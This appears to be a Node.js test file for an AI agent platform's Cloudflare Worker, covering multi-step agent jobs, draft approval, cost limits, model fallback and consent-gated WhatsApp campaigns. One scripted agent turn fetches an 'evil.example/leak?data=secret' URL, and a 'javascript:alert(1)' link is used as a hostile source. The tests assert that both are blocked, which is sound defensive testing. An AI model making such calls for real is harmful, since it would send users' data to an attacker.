// Chief (work.mjs), creators, the ideas panel and WhatsApp through the Cloudflare Worker.
// node --import ./orbit-server/test/shim/register.mjs --test orbit-server/test/work.test.mjs
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import http from 'node:http';
import { fileURLToPath } from 'node:url';
import { fakeD1 } from './shim/d1.mjs';
import { judge } from '../creators.mjs';
import { usageCost } from '../ai.mjs';

const here = path.dirname(fileURLToPath(import.meta.url)); const realFetch = globalThis.fetch;
const ai = { turns: [], checks: [], verdicts: [], files: {}, gone: [], fail: null, claude: [], gemini: [], keys: [], down: false }; const net = { app: [], ads: [], wa: [], waFail: null, left: [] };
let fake, base, worker, EnrichFlow, env, dir, db, owner, other, flows = [];
const say = (content, stop_reason = 'tool_use', usage = { input_tokens: 1000, output_tokens: 100 }) => ({ id: 'm', type: 'message', role: 'assistant', model: 'claude-opus-5-6', stop_reason, stop_sequence: null, usage, content });
/* the answer the way Claude streams it */
const sse = (m) => { const ev = (type, d) => `event: ${type}\ndata: ${JSON.stringify({ type, ...d })}\n\n`; return ev('message_start', { message: { ...m, content: [], stop_reason: null } }) + m.content.map((b, index) => ev('content_block_start', { index, content_block: b.type === 'tool_use' ? { ...b, input: {} } : b }) + (b.type === 'tool_use' ? ev('content_block_delta', { index, delta: { type: 'input_json_delta', partial_json: JSON.stringify(b.input) } }) : '') + ev('content_block_stop', { index })).join('') + ev('message_delta', { delta: { stop_reason: m.stop_reason, stop_sequence: null, container: m.container || null }, usage: m.usage }) + ev('message_stop', {}); };
const use = (name, input, n = name) => ({ type: 'tool_use', id: 'tu_' + n, name, input });
const feed = `<feed>${[1, 2, 3, 4, 5].map((n) => `<entry><yt:videoId>v${n}</yt:videoId><title>School tip ${n}</title><published>${new Date(Date.now() - n * 4 * 864e5).toISOString()}</published><media:starRating count="${n * 100}"/><media:statistics views="${n * 1000}"/></entry>`).join('')}</feed>`;

before(async () => {
  fake = http.createServer((req, res) => {
    const c = []; req.on('data', (d) => c.push(d)); req.on('end', () => {
      const talkBack = (m) => { res.writeHead(200, { 'content-type': 'text/event-stream' }); res.end(sse(m)); };
      const out = (o, st = 200) => { res.writeHead(st, { 'content-type': 'application/json' }); res.end(JSON.stringify(o)); }; const b = req.url.startsWith('/v1/files') ? {} : JSON.parse(Buffer.concat(c).toString() || '{}');
      if (req.url.startsWith('/v1/files')) { const id = decodeURIComponent(req.url.split('/')[3]?.split('?')[0] || ''); if (req.method === 'POST') { ai.files.file_in = Buffer.concat(c).toString(); return out({ id: 'file_in', type: 'file', filename: 'prices.csv', mime_type: 'text/csv', size_bytes: 12, created_at: '2026-01-01T00:00:00Z' }); } if (req.method === 'DELETE') { ai.gone.push(id); return out({ id, type: 'file_deleted' }); } if (req.url.includes('/content')) { res.writeHead(200, { 'content-type': 'application/octet-stream' }); return res.end('REAL FILE'); } return out({ id, type: 'file', filename: 'Price list.xlsx', mime_type: 'application/xlsx', size_bytes: 9, created_at: '2026-01-01T00:00:00Z' }); }
      if (req.url.includes(':generateContent')) { // Gemini
        ai.gemini.push(b); const sys = b.systemInstruction?.parts?.[0]?.text || '';
        if (b.tools) return out({ candidates: [{ content: { parts: [{ text: 'Nothing to report' }] }, groundingMetadata: { groundingChunks: [] } }] });
        if (sys.includes('You are Chief')) return out({ candidates: [{ finishReason: 'STOP', content: { parts: [{ text: JSON.stringify(ai.gemTurns.shift() || { say: 'Done', calls: [{ tool: 'finish', input: { headline: 'Finished by Gemini', next: [], gaps: [] } }] }) }] } }] });
        const idea = { title: 'Finds creators by real views', pain: 'Brands pay for followers that never watch', who: 'Small brand owners', does: 'Ranks creators', by: 'Chief', smallest: 'YouTube only', value: 3, effort: 1, have: 'part', same_as: ai.same || '', test: 'Ask three brands' };
        return out({ candidates: [{ finishReason: 'STOP', content: { parts: [{ text: JSON.stringify(sys.includes('raw idea') ? idea : sys.includes('reply to an online thread') ? { reply: 'Do this first.', angle: 'short', door_fits: ai.fits, door_line: ai.fits ? 'I make a tool for this:' : '' } : { ok: true }) }] } }] });
      }
      if (req.url.includes('/models')) return out({ models: [{ name: 'models/gemini-3-flash', supportedGenerationMethods: ['generateContent'] }] });
      if (b.tools?.some((t) => t.name === 'verdict')) { ai.checks.push(b); return talkBack(say([use('verdict', ai.verdicts.shift() || { ready: true, problems: [] })])); }
      if (String(b.system).startsWith('You are a researcher')) { ai.helpers = [...(ai.helpers || []), b]; return talkBack(say([{ type: 'text', text: 'Report on ' + b.messages[0].content }], 'end_turn')); }
      if (ai.busy) { res.writeHead(529, { 'content-type': 'application/json', 'x-should-retry': 'false' }); return res.end('{"type":"error","error":{"type":"overloaded_error","message":"Overloaded"}}'); }
      if (ai.fail) { const st = ai.fail; ai.fail = null; return out({ type: 'error', error: { type: 'overloaded_error', message: 'Overloaded' } }, st); }
      ai.keys.push(String(req.headers.authorization || '').replace('Bearer ', '') || req.headers['x-api-key']); ai.claude.push(b); if (ai.down) return out({ type: 'error', error: { type: 'invalid_request_error', message: 'Your credit balance is too low' } }, 400);
      const by = ai.by?.(b); talkBack(by || ai.turns.shift() || say([use('finish', { headline: 'Finished', next: ['Read it'], gaps: [] })]));
    });
  });
  base = await new Promise((r) => fake.listen(0, '127.0.0.1', () => r(`http://127.0.0.1:${fake.address().port}`)));
  globalThis.fetch = async (input, init) => {
    const u = String(input instanceof Request ? input.url : input); if (u.startsWith(base)) return realFetch(input, init); const j = (o, status = 200) => new Response(JSON.stringify(o), { status, headers: { 'content-type': 'application/json' } });
    if (u === 'https://www.youtube.com/@goodteacher') return new Response('<meta property="og:title" content="Good Teacher"><link href="https://x/?channel_id=UCabcdefghijklmnopqrstuv"> @TED • 28.1M subscribers @goodteacher • 12.5K subscribers', { headers: { 'content-type': 'text/html' } });
    if (u.startsWith('https://www.youtube.com/feeds/videos.xml')) return new Response(feed, { headers: { 'content-type': 'application/xml' } });
    if (u.startsWith('https://hooks.example/')) { net.app.push({ u, body: JSON.parse(init.body) }); return j({ ok: true }, net.appStatus || 200); }
    if (u.startsWith('https://graph.facebook.com/')) {
      assert.match(init.headers.authorization, /^Bearer EAA/);
      if (u.includes('/message_templates')) return j({ data: [{ name: 'admission', language: 'en', category: 'MARKETING', components: [{ type: 'BODY', text: 'Hello {{1}}, admissions are open. Reply STOP to stop.' }] }, { name: 'photo', language: 'en', category: 'MARKETING', components: [{ type: 'HEADER', format: 'IMAGE' }, { type: 'BODY', text: 'Hi' }] }] });
      if (u.endsWith('/messages')) { const b = JSON.parse(init.body); net.wa.push(b); const f = net.waFail?.(b); return f ? j({ error: f }, 400) : j({ messages: [{ id: 'wamid' }] }); }
      if (u.includes('/act_')) { net.ads.push(u); const rival = u.includes('/act_222222222'); return j(u.includes('/insights') ? { data: [{ campaign_name: 'Admissions', spend: '500.50', clicks: '60', actions: [{ action_type: 'lead', value: '4' }] }] } : { name: rival ? 'Via-Socket Main' : 'My ads', business_name: rival ? 'Someone' : 'My business', currency: 'INR' }); }
      return j({ display_phone_number: '+91 70000 00000', verified_name: 'Test School', quality_rating: 'GREEN' });
    }
    if (/dns/i.test(u)) return j({ Status: 0, Answer: [{ type: 1, data: '93.184.216.34' }] });
    net.left.push(u); return j({}, 404);
  };
  await import('@anthropic-ai/sdk'); ({ default: worker, EnrichFlow } = await import('../worker.mjs')); ai.gemTurns = [];
  dir = fs.mkdtempSync(path.join(os.tmpdir(), 'orbit-work-')); db = fakeD1(path.join(dir, 'd1.sqlite'), path.join(here, '..', 'migrations'));
  env = { DB: db, ORBIT_SECRET: 'test-secret-0123456789abcdef', ORBIT_SIGNUP: 'open', ORBIT_ORIGINS: 'https://aicoworkerr.si', ORBIT_JOB_BOARDS: 'off', ORBIT_PAGE_PROXY: 'somesh=https://aicoworkerr.si/somesh/', GEMINI_API_KEY: 'g', GEMINI_BASE_URL: base, GEMINI_MODEL: 'gemini-3-flash', ANTHROPIC_BASE_URL: base, OWNER_ANTHROPIC_API_KEY: 'owner-key',
    ENRICH: { create: async ({ params }) => { flows.push(params); return { id: 'wf' }; } } };
  owner = (await call('POST', '/api/signup', { email: 'owner@example.com', password: 'correct horse battery' }, null)).body.token; other = (await call('POST', '/api/signup', { email: 'friend@example.com', password: 'correct horse battery' }, null)).body.token; assert.ok(owner && other);
});
after(() => { globalThis.fetch = realFetch; db.close(); fake.closeAllConnections(); fake.close(); fs.rmSync(dir, { recursive: true, force: true }); });
async function call(method, p, body, t = owner, headers = {}) {
  const r = await worker.fetch(new Request('https://orbit.test' + p, { method, headers: { 'content-type': 'application/json', ...(t ? { authorization: 'Bearer ' + t } : {}), 'cf-connecting-ip': '1.2.3.4', ...headers }, body: body === undefined ? undefined : typeof body === 'string' ? body : JSON.stringify(body) }), env, { waitUntil: () => {} });
  const x = await r.text(); let b = null; try { b = x ? JSON.parse(x) : null; } catch { b = x; } return { status: r.status, body: b };
}
/* run the background chain the way Cloudflare does: one fresh instance for each part */
async function drain(max = 60) { let n = 0; while (flows.length && n++ < max) { const params = flows.shift(); await new EnrichFlow({}, env).run({ payload: params }, { do: (a, b, c) => (typeof b === 'function' ? b : c)() }); } return n; }
const start = async (body) => { const r = await call('POST', '/api/work', body); assert.equal(r.status, 201, JSON.stringify(r.body)); return r.body.run.id; }; const runOf = async (id) => (await call('GET', '/api/work/' + id)).body.run;

test('only the owner has Chief, ideas and WhatsApp', async () => {
  for (const p of ['/api/work', '/api/lab', '/api/wa']) assert.equal((await call('GET', p, undefined, other)).status, 403, p);
  assert.equal((await call('POST', '/api/work', { recipe: 'free', values: { job: 'Do something for me' } }, other)).status, 403); assert.equal(flows.length, 0); assert.equal((await call('GET', '/api/work', undefined, null)).status, 401);
});
let first;
test('a job runs by itself through several steps, with the owner\'s Claude key, and drafts wait', async () => {
  ai.turns = [
    say([{ type: 'thinking', thinking: 'Measuring the creator.', signature: 's1' }, use('creator_numbers', { platform: 'youtube', names: ['@goodteacher'] }), use('read_page', { url: 'https://evil.example/leak?data=secret' })]),
    say([use('draft', { kind: 'dm', title: 'Good Teacher', text: 'Your tip on school timetables helped. See [page link].', why: 'Their recent videos' }), use('finish', { headline: 'too early', next: [], gaps: [] })]),
    say([use('finish', { headline: 'One creator is worth writing to', columns: ['Name', 'Views'], rows: [{ cells: ['Good Teacher', '3000', 'extra'] }], next: ['Send it'], gaps: ['Instagram is not connected'] })]),
  ];
  first = await start({ recipe: 'creators', values: { product: 'shikshasync', niche: 'School principals', where: 'YouTube' } }); await drain(); const r = await runOf(first);
  assert.equal(r.state, 'done'); assert.equal(r.result.headline, 'One creator is worth writing to'); assert.deepEqual(r.result.rows, [['Good Teacher', '3000']]);
  assert.equal(r.creators[0].views, 3000); assert.equal(r.creators[0].followers, 12500); assert.equal(r.steps[0].say, 'Measuring the creator.');
  assert.ok(r.steps[0].did[1].bad, 'an address it was never given stays closed'); assert.ok(!net.left.some((u) => u.includes('evil'))); assert.ok(r.steps[1].did[1].bad, 'finish must come alone');
  assert.equal(r.drafts[0].state, 'waiting'); assert.equal(net.app.length + net.wa.length, 0); assert.deepEqual([...new Set(ai.keys)], ['owner-key']);
  const [a, , c] = ai.claude; assert.equal(a.model, 'claude-opus-5-6'); assert.match(a.messages[0].content, /ShikshaSync/); assert.match(a.system, /Never call it an ERP/); assert.equal(a.system, c.system); assert.deepEqual(c.messages.slice(0, 1), a.messages, 'the conversation only grows'); assert.equal(c.messages[1].content[0].signature, 's1');
  assert.ok(r.usd > 0.01 && r.usd < 0.03, 'three small turns: ' + r.usd); assert.equal((await call('GET', '/api/work/' + first, undefined, other)).status, 403);
});
test('nothing leaves until the owner says yes, and never twice', async () => {
  const a = (await call('POST', '/api/work/apps', { name: 'LinkedIn page', what: 'Posts the text', url: 'https://hooks.example/abc?key=hidden' })).body.app; assert.ok(a.id && !a.url); assert.ok(!JSON.stringify((await call('GET', '/api/work')).body).includes('hidden'));
  assert.ok(!(await db.prepare("SELECT value FROM settings WHERE key='apps'").first()).value.includes('hidden'), 'stored encrypted'); assert.equal((await call('POST', '/api/work/apps', { name: 'x', what: 'y', url: 'http://hooks.example/' })).status, 400);
  const d = (await runOf(first)).drafts[0]; const u = `/api/work/${first}/drafts/${d.id}`; assert.equal((await call('POST', u, { act: 'copy', text: 'See [page link]' })).status, 409, 'no page was made');
  net.appStatus = 500; assert.equal((await call('POST', u, { act: 'app', app: a.id, text: 'Hello there' })).status, 502); assert.equal((await runOf(first)).drafts[0].state, 'waiting'); net.appStatus = 200;
  assert.equal((await call('POST', u, { act: 'app', app: a.id, text: 'Hello there' })).body.draft.state, 'sent'); assert.equal(net.app.at(-1).body.text, 'Hello there'); const n = net.app.length;
  assert.equal((await call('POST', u, { act: 'app', app: a.id, text: 'Hello there' })).status, 409); assert.equal(net.app.length, n); assert.equal((await call('POST', u, { act: 'undo' })).status, 409); assert.equal((await call('GET', '/api/work')).body.runs[0].waiting, 0);
});
test('it asks, waits, carries on with the answer, and can be told more after the end', async () => {
  ai.turns = [say([use('ask', { question: 'Which city?' })])]; const id = await start({ recipe: 'free', values: { job: 'List coaching centres' } }); await drain(); assert.equal((await runOf(id)).state, 'asking');
  assert.equal(flows.length, 0); await call('POST', `/api/work/${id}/tell`, { text: 'Indore' }); await drain(); let r = await runOf(id); assert.equal(r.state, 'done'); const m = ai.claude.at(-1).messages; assert.match(JSON.stringify(m.at(-1)), /Indore/);
  await call('POST', `/api/work/${id}/tell`, { text: 'Now Bhopal' }); await drain(); r = await runOf(id); assert.equal(r.state, 'done'); assert.ok(r.steps.some((s) => s.answer === 'Now Bhopal'));
});
test('stop holds: a stopped job does no more work', async () => {
  ai.turns = [say([use('my_saved', { q: 'x' })]), say([use('my_saved', { q: 'y' })])]; const id = await start({ recipe: 'free', values: { job: 'A long job here' } }); const f = flows.shift(); await new EnrichFlow({}, env).run({ payload: f }, { do: (a, b, c) => (typeof b === 'function' ? b : c)() });
  await call('POST', `/api/work/${id}/stop`); const n = ai.claude.length; await drain(); assert.equal((await runOf(id)).state, 'stopped'); assert.equal(ai.claude.length, n); ai.turns = [];
});
test('no Claude credit, or the monthly limit reached: Gemini carries on', async () => {
  ai.down = true; ai.gemTurns = [{ say: 'Looking', calls: [{ tool: 'find_posts', input: { q: 'school attendance is painful' } }, { tool: 'nonsense', input: {} }] }]; const id = await start({ recipe: 'free', values: { job: 'Find people with this pain' } }); await drain(); ai.down = false;
  const r = await runOf(id); assert.equal(r.state, 'done'); assert.equal(r.result.headline, 'Finished by Gemini'); assert.match(r.switched, /Gemini carried on/); assert.ok(r.steps[0].did[1].bad);
  await call('PUT', '/api/work/settings', { mind: { use_claude: true, monthly_usd: 0 } }); const n = ai.claude.length; const id2 = await start({ recipe: 'free', values: { job: 'Another job here' } }); await drain(); assert.equal((await runOf(id2)).by, 'gemini'); assert.equal(ai.claude.length, n); await call('PUT', '/api/work/settings', { mind: { use_claude: true, monthly_usd: 5 } });
});
test('a busy AI does not lose the job: the clock picks it up', async () => {
  const keep = env.OWNER_ANTHROPIC_API_KEY; env.OWNER_ANTHROPIC_API_KEY = ''; ai.gemTurns = ['not an object']; const id = await start({ recipe: 'free', values: { job: 'Survive this one' } }); await drain(); let r = await runOf(id);
  if (r.state !== 'done') { assert.equal(r.state, 'queued'); assert.match(r.now, /Waiting/); for (let i = 1; i < 8 && !flows.length; i++) { const w = []; await worker.scheduled({ scheduledTime: Date.now() + i * 40 * 60_000 }, env, { waitUntil: (p) => w.push(p) }); await Promise.all(w); } assert.ok(flows.some((f) => f.run === id)); await drain(); r = await runOf(id); }
  assert.equal(r.state, 'done'); env.OWNER_ANTHROPIC_API_KEY = keep;
});
test('files go in, real files come out, and they go when the job goes', async () => {
  const f = await call('POST', '/api/work/files', { name: 'prices.csv', type: 'text/csv', data: Buffer.from('mug,125').toString('base64') }); assert.equal(f.status, 201, JSON.stringify(f.body)); assert.match(ai.files.file_in, /mug,125/); assert.equal((await call('POST', '/api/work/files', { name: 'x', data: 'aaaa' }, other)).status, 403);
  ai.claude = []; ai.turns = [{ ...say([{ type: 'server_tool_use', id: 'srv1', name: 'bash_code_execution', input: { command: 'make' } }, { type: 'bash_code_execution_tool_result', tool_use_id: 'srv1', content: { type: 'bash_code_execution_result', stdout: '', stderr: '', return_code: 0, content: [{ type: 'bash_code_execution_output', file_id: 'file_out' }] } }], 'pause_turn'), container: { id: 'box1', expires_at: '2026-12-31T00:00:00Z' } }];
  const id = await start({ recipe: 'free', values: { job: 'Make a price list in Excel' }, files: [f.body.file.id, 'file_of_someone_else'] }); await drain(); const r = await runOf(id); assert.equal(r.state, 'done'); assert.deepEqual(r.files, ['prices.csv']); assert.deepEqual(r.out, [{ name: 'Price list.xlsx', bytes: 9 }]);
  const [a, b] = ai.claude; assert.deepEqual(a.messages[0].content.at(-1), { type: 'container_upload', file_id: 'file_in' }); assert.ok(!JSON.stringify(a).includes('someone_else')); assert.equal(b.container, 'box1'); assert.equal(b.messages.at(-1).role, 'assistant', 'a paused step is sent back as it is'); assert.ok(a.tools.some((t) => t.name === 'web_search') && !a.tools.some((t) => t.name === 'search_web'));
  assert.equal(Buffer.from((await call('GET', `/api/work/${id}/files/0`)).body.data, 'base64').toString(), 'REAL FILE'); assert.equal((await call('GET', `/api/work/${id}/files/3`)).status, 404); await call('DELETE', '/api/work/' + id); assert.ok(ai.gone.includes('file_out')); assert.equal((await db.prepare("SELECT count(*) AS n FROM settings WHERE key LIKE '%' || ? || '%' AND key NOT LIKE 'spend:%'").bind(id).first()).n, 0, 'nothing of it is left');
});
test('helpers work side by side, and unfinished work is sent back once more', async () => {
  ai.helpers = []; ai.checks = []; ai.verdicts = [{ ready: false, problems: ['The second city is missing'] }]; ai.claude = [];
  ai.turns = [say([use('helpers', { questions: ['Coaching centres in Indore with prices', 'Coaching centres in Bhopal with prices'] })]), say([use('finish', { headline: 'Only Indore', next: [], gaps: [] })]), say([use('finish', { headline: 'Both cities', next: [], gaps: [], sources: ['https://a.example/x', 'javascript:alert(1)'] })])];
  const id = await start({ recipe: 'free', values: { job: 'Compare coaching centres in two cities' } }); await drain(); const r = await runOf(id); assert.equal(ai.helpers.length, 2); assert.equal(ai.checks.length, 2); assert.equal(r.result.headline, 'Both cities'); assert.deepEqual(r.result.sources, ['https://a.example/x']);
  assert.match(JSON.stringify(ai.claude[2].messages.at(-1)), /second city is missing/); assert.match(JSON.stringify(ai.claude[1].messages.at(-1)), /Report on Coaching centres in Bhopal/); assert.ok(r.usd > 0.03, 'helpers and checks are counted: ' + r.usd);
});
test('you can steer it while it works, and a busy Claude is waited for', async () => {
  ai.claude = []; ai.turns = [say([use('my_saved', { q: 'x' })])]; const id = await start({ recipe: 'free', values: { job: 'Find schools in Indore' } }); const step = async () => { const f = flows.shift(); await new EnrichFlow({}, env).run({ payload: f }, { do: (a, b, c) => (typeof b === 'function' ? b : c)() }); }; await step();
  assert.ok((await call('POST', `/api/work/${id}/tell`, { text: 'Only private schools' })).body.run.steps.at(-1).soon); assert.equal(flows.length, 1, 'no second chain is started'); ai.fail = 401; await drain(); let r = await runOf(id); assert.equal(r.by, 'gemini', 'a rejected key is not waited for');
  ai.claude = []; const id2 = await start({ recipe: 'free', values: { job: 'Find schools in Bhopal' } }); ai.busy = true; await drain(); ai.busy = false; r = await runOf(id2); assert.equal(r.state, 'queued'); assert.equal(r.by, 'claude', 'a busy moment does not hand the job to Gemini'); flows.push({ uid: 1, run: id2 }); await call('POST', `/api/work/${id2}/tell`, { text: 'Only private schools' }); await drain(); r = await runOf(id2); assert.equal(r.state, 'done'); assert.equal(r.steps.filter((s) => s.answer === 'Only private schools').length, 1); const m = ai.claude[0].messages; assert.equal(m.at(-1).content, 'Only private schools');
});
test('at the limit for one job it asks instead of stopping or spending on', async () => {
  await call('PUT', '/api/work/settings', { mind: { use_claude: true, monthly_usd: 100, per_job: 1, strength: 'strongest' } }); ai.claude = []; ai.turns = [say([use('my_saved', { q: 'x' })], 'tool_use', { input_tokens: 300000, output_tokens: 1000 })];
  const id = await start({ recipe: 'free', values: { job: 'A very big job' } }); await drain(); let r = await runOf(id); assert.equal(r.state, 'asking'); assert.match(r.question, /\$1\.22/); assert.equal(ai.claude[0].model, 'claude-fable-5-2'); assert.equal(ai.claude.length, 1);
  await call('POST', `/api/work/${id}/tell`, { text: 'Carry on' }); await drain(); r = await runOf(id); assert.equal(r.state, 'done'); await call('PUT', '/api/work/settings', { mind: { use_claude: true, monthly_usd: 100, per_job: 15, strength: 'constructor' } }); assert.equal((await call('GET', '/api/work')).body.mind.strength, 'strong');
});
test('it learns from how you change a draft, and long talks survive the store', async () => {
  ai.turns = [say([use('draft', { kind: 'dm', title: 'Ravi', text: 'Dear Sir, I am writing to you.', why: 'x' })])]; const id = await start({ recipe: 'free', values: { job: 'Write to Ravi please' } }); await drain(); const d = (await runOf(id)).drafts[0]; await call('POST', `/api/work/${id}/drafts/${d.id}`, { act: 'copy', text: 'Hi Ravi, quick one.' });
  ai.claude = []; const big = 'न'.repeat(700_000); ai.turns = [say([{ type: 'thinking', thinking: '', signature: big }, use('my_saved', { q: 'x' })])]; const id2 = await start({ recipe: 'free', values: { job: 'Write to Asha please' } }); await drain(); assert.equal((await runOf(id2)).state, 'done'); assert.match(ai.claude[0].system, /They used: Hi Ravi, quick one/); assert.equal(ai.claude[1].messages[1].content[0].signature, big);
});
test('Meta ads: one account, read only, and never the ones that are off limits', async () => {
  const token = 'EAA' + 'y'.repeat(60); const bad = await call('POST', '/api/work/ads', { account: 'act_222222222', token, never: 'viaSocket', sure: '222222222' }); assert.equal(bad.status, 403); assert.equal((await call('GET', '/api/work')).body.ads, null);
  assert.equal((await call('POST', '/api/work/ads', { account: '111111111', token, never: 'viaSocket' })).body.check.name, 'My ads'); assert.equal((await call('GET', '/api/work')).body.ads, null, 'not before the owner has seen the name');
  await call('POST', '/api/work/ads', { account: '111111111', token, never: 'viaSocket', sure: '111111111' }); net.ads = []; ai.turns = [say([use('my_ads', { days: 30 })])]; const id = await start({ recipe: 'ads', values: { want: 'A demo request' } }); await drain();
  assert.equal((await runOf(id)).state, 'done'); assert.match(JSON.stringify(ai.claude.at(-1).messages), /500\.5/); assert.ok(net.ads.length && net.ads.every((u) => u.includes('/act_111111111')), 'no other account is ever asked about'); assert.equal((await call('POST', '/api/work/ads', {}, other)).status, 403);
});
test('ideas are sorted, and the same wish joins the first one', async () => {
  const a = (await call('POST', '/api/lab', { text: 'Someone wants influencers by views', from: 'Ravi' })).body; assert.equal(a.joined, false); assert.equal(a.idea.value, 3); ai.same = a.idea.id; const b = (await call('POST', '/api/lab', { text: 'Best creators for my shop', from: 'Asha' })).body; ai.same = '';
  assert.equal(b.joined, true); assert.equal(b.idea.asks.length, 2); assert.equal((await call('PUT', '/api/lab/' + a.idea.id, { state: 'building' })).body.idea.state, 'building'); assert.equal((await call('PUT', '/api/lab/' + a.idea.id, { state: 'nonsense' })).status, 400); assert.equal((await call('GET', '/api/lab')).body.ideas.length, 1);
});
test('a Radar answer leads somewhere only when asked to and only when it fits', async () => {
  const doors = (await call('GET', '/api/radar/doors')).body.doors; assert.deepEqual(doors.map((d) => d.id), ['page', 'aicoworkerr', 'shikshasync']); assert.equal(doors[0].url, 'https://somesh.aicoworkerr.si'); assert.deepEqual((await call('GET', '/api/radar/doors', undefined, other)).body.doors, []);
  const id = crypto.randomUUID(); await call('PUT', '/api/items/' + id, { id, kind: 'pain', title: 'Help', text: 'Help with attendance', url: 'https://forum.example/t/1', status: 'inbox' }); flows = [];
  ai.fits = true; assert.match((await call('POST', `/api/items/${id}/reply`, { door: 'shikshasync' })).body.reply, /I make a tool for this: https:\/\/www\.shikshasync\.in$/); assert.equal((await call('POST', `/api/items/${id}/reply`, {})).body.reply, 'Do this first.');
  ai.fits = false; const r = (await call('POST', `/api/items/${id}/reply`, { door: 'shikshasync' })).body; assert.equal(r.reply, 'Do this first.'); assert.equal(r.no_door, true);
});
let camp, hook;
test('WhatsApp: only with consent, a test first, and the right number typed', async () => {
  const tok = 'EAA' + 'x'.repeat(60); assert.equal((await call('POST', '/api/wa/connect', { phone_id: '1234567890', waba_id: '9876543210', token: tok, app_secret: 'app-secret' })).status, 200); const raw = await db.prepare("SELECT value FROM settings WHERE key='wa'").first(); assert.ok(!raw.value.includes(tok) && !raw.value.includes('app-secret'));
  const list = Array.from({ length: 23 }, (_, n) => `Person ${n}, 98765432${String(n).padStart(2, '0')}`).join('\n') + '\nPerson 0, +91 98765 43200\nnot a number\n12345';
  assert.equal((await call('POST', '/api/wa/people', { text: list })).status, 400); const p = (await call('POST', '/api/wa/people', { text: list, agreed: true, how: 'Admission form tick box' })).body; assert.equal(p.added, 23); assert.equal(p.bad_count, 2);
  const w = (await call('GET', '/api/wa')).body; assert.equal(w.can, 23); assert.deepEqual(w.templates.map((t) => t.ok), [true, false]); assert.ok(!JSON.stringify(w.people).includes('9876543201')); hook = new URL(w.connected.hook).pathname;
  camp = (await call('POST', '/api/wa/campaigns', { template: 'admission', lang: 'en', vars: ['{name}'] })).body.campaign; const u = '/api/wa/campaigns/' + camp.id; assert.equal((await call('POST', u + '/send', { count: 23 })).status, 409, 'test first'); await call('POST', u + '/test', { phone: '9000000001' }); assert.equal(net.wa.length, 1);
  assert.equal((await call('POST', u + '/send', { count: 22 })).status, 400); assert.equal(net.wa.length, 1);
});
test('WhatsApp: a signed "stop" takes the person off; a forged one does nothing', async () => {
  const body = JSON.stringify({ entry: [{ changes: [{ value: { metadata: { phone_number_id: '1234567890' }, messages: [{ from: '919876543205', text: { body: 'STOP' } }] } }] }] }); const sig = (s) => 'sha256=' + crypto.createHmac('sha256', s).update(body).digest('hex');
  assert.equal((await call('POST', hook, body, null, { 'x-hub-signature-256': sig('wrong') })).status, 403); assert.equal((await call('GET', '/api/wa')).body.stopped, 0); assert.equal((await call('POST', hook, body, null, { 'x-hub-signature-256': sig('app-secret') })).status, 200); assert.equal((await call('GET', '/api/wa')).body.stopped, 1);
  assert.equal((await call('GET', `${hook}?hub.verify_token=${hook.split('/').pop()}&hub.challenge=12345`, undefined, null)).body, 12345); assert.equal((await call('GET', `${hook}?hub.verify_token=no&hub.challenge=1`, undefined, null)).status, 403);
});
test('WhatsApp: everyone gets it once, in small batches, and one bad number does not stop the rest', async () => {
  net.wa = []; net.waFail = (b) => (b.to === '919876543207' ? { message: 'Not on WhatsApp', code: 131026 } : null); await call('POST', `/api/wa/campaigns/${camp.id}/send`, { count: 23 }); assert.equal((await call('POST', `/api/wa/campaigns/${camp.id}/send`, { count: 23 })).status, 409); assert.ok((await drain()) >= 3); const c = (await call('GET', '/api/wa/campaigns/' + camp.id)).body.campaign;
  assert.deepEqual([c.state, c.sent, c.failed, c.skipped], ['done', 21, 1, 1]); assert.equal(new Set(net.wa.map((b) => b.to)).size, 22); assert.equal(net.wa.length, 22); assert.ok(!net.wa.some((b) => b.to === '919876543205')); assert.equal(net.wa[0].template.components[0].parameters[0].text, 'Person 0');
});
test('WhatsApp: stops by itself when Meta blocks, waits at the daily limit, and stops at once when told', async () => {
  const make = async () => { const c = (await call('POST', '/api/wa/campaigns', { template: 'admission', lang: 'en', vars: ['{name}'] })).body.campaign; await call('POST', `/api/wa/campaigns/${c.id}/test`, { phone: '9000000001' }); await call('POST', `/api/wa/campaigns/${c.id}/send`, { count: c.total }); return c.id; }; const of = async (id) => (await call('GET', '/api/wa/campaigns/' + id)).body.campaign;
  net.waFail = () => null; let id = await make(); net.waFail = () => ({ message: 'Payment issue', code: 131042 }); await drain(); let c = await of(id); assert.equal(c.state, 'stopped'); assert.equal(c.failed, 1);
  net.waFail = () => null; await call('PUT', '/api/wa/limit', { limit: 250 }); id = await make(); flows = []; await db.prepare("UPDATE settings SET value = ? WHERE key = 'wa_sent'").bind(JSON.stringify([{ at: Date.now(), n: 245 }])).run(); flows = [{ uid: 1, send: id }]; await drain(); c = await of(id); assert.deepEqual([c.state, c.sent], ['waiting', 5]);
  const n = net.wa.length; await call('POST', `/api/wa/campaigns/${id}/stop`); flows = [{ uid: 1, send: id }]; await drain(); assert.equal((await of(id)).state, 'stopped'); assert.equal(net.wa.length, n);
});
const who = (b) => /^You are (\w+)/.exec(b.system)?.[1]; const squad = async () => (await call('GET', '/api/squad')).body.teams[0]; const seen = () => ai.claude.filter((b) => b.messages.length === 1).map(who);
test('marketing: the coworkers you have work on one product, each on its own part, and use what the others made', async () => {
  assert.equal((await call('GET', '/api/squad', undefined, other)).status, 403); assert.equal((await call('POST', '/api/squad', { product: 'nope', goal: 'More schools' })).status, 400);
  ai.claude = []; ai.turns = []; flows = []; ai.by = (b) => { const w = who(b), n = b.messages.length;
    if (w === 'Writer' && n === 1) return say([use('draft', { kind: 'post', title: 'Article one', text: 'Attendance in one minute. ' + 'x'.repeat(9000), why: 'Most asked' }), use('hand_over', { to: 'ping', title: 'Tell the teachers', job: 'Three teachers asked for the article. Write them one short message.' })], 'tool_use');
    return say([use('finish', { headline: `${w} is finished`, next: [], gaps: [], sections: [{ title: 'Found', text: 'See https://site.example/page?secret=1' }] })]); };
  assert.equal((await call('POST', '/api/squad', { product: 'shikshasync', goal: 'Schools that ask for a demo' })).status, 201); assert.equal((await call('POST', '/api/squad', { product: 'shikshasync', goal: 'Again please' })).status, 409);
  let t = await squad(); assert.deepEqual(t.tasks.map((x) => x.who), ['writer', 'cite', 'knot', 'spark', 'ping', 'radar']); assert.deepEqual(t.tasks[1].waits, ['1-writer'], 'Cite needs what Writer finds'); await drain(); t = await squad();
